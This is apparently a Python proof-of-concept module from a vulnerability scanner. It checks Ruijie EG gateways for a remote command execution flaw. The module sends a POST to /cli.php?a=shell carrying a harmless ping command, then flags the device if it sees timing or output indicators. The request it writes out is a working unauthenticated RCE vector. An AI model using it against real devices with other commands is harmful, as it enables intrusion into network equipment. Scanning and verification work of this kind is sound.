"""锐捷 EG易网关 远程命令执行漏洞 POC

漏洞说明:
    锐捷 EG易网关的 /cli.php?a=shell 接口存在远程命令执行漏洞，
    攻击者可通过构造特定 POST 数据在设备上执行任意系统命令。

参考:
    - eeeeeeeeee-code/POC: wpoc/锐捷/锐捷-EG易网关存在RCE漏洞.md
"""

import asyncio
from modules.poc.base import BasePOC
from utils.logger import ScanResult


class RuijieEGRCEPOC(BasePOC):
    tags = ["rce", "ruijie"]
    name = "锐捷 EG易网关 远程命令执行"
    severity = "critical"
    category = "远程代码执行"
    poc_id = "RuijieEGRCE"

    # 无害验证命令
    VERIFY_CMD = "ping 127.0.0.1 -c 3"
    VERIFY_TIMEOUT = 8

    async def check(self):
        url = self._build_url("/cli.php?a=shell")

        data = {
            "notdelay": "true",
            "command": self.VERIFY_CMD,
        }

        try:
            start = asyncio.get_event_loop().time()
            resp = await self.http.post(
                url,
                data=data,
                headers={
                    "Content-Type": "application/x-www-form-urlencoded",
                    "X-Requested-With": "XMLHttpRequest",
                },
                timeout=self.VERIFY_TIMEOUT,
            )
            elapsed = asyncio.get_event_loop().time() - start
        except Exception:
            return None

        if not resp or resp.get("status") not in (200, 500):
            return None

        text = resp.get("text", "")

        # 验证逻辑：
        # 1. 响应耗时显著增长（>2秒）
        # 2. 或响应包含命令执行特征（如 ping 的统计信息）
        ping_indicators = ["ttl=", "time=", "bytes from", " packets transmitted", "root:"]
        has_ping_output = any(ind in text.lower() for ind in ping_indicators)

        if elapsed > 2.0 or has_ping_output:
            # 排除登录页误报
            if "login" not in text.lower() or has_ping_output:
                self.logger.add_result(ScanResult(
                    module="漏洞扫描",
                    name=self.name,
                    severity=self.severity,
                    target=url,
                    detail="锐捷 EG易网关 /cli.php?a=shell 接口存在远程命令执行漏洞，"
                           "可通过 command 参数执行任意系统命令。",
                    evidence=f"请求耗时 {elapsed:.1f}s，响应包含命令执行特征: {has_ping_output}",
                    solution="升级锐捷 EG易网关固件至官方安全版本；限制 /cli.php 接口访问。",
                    references=["https://github.com/eeeeeeeeee-code/POC"],
                ))
                return True

        return None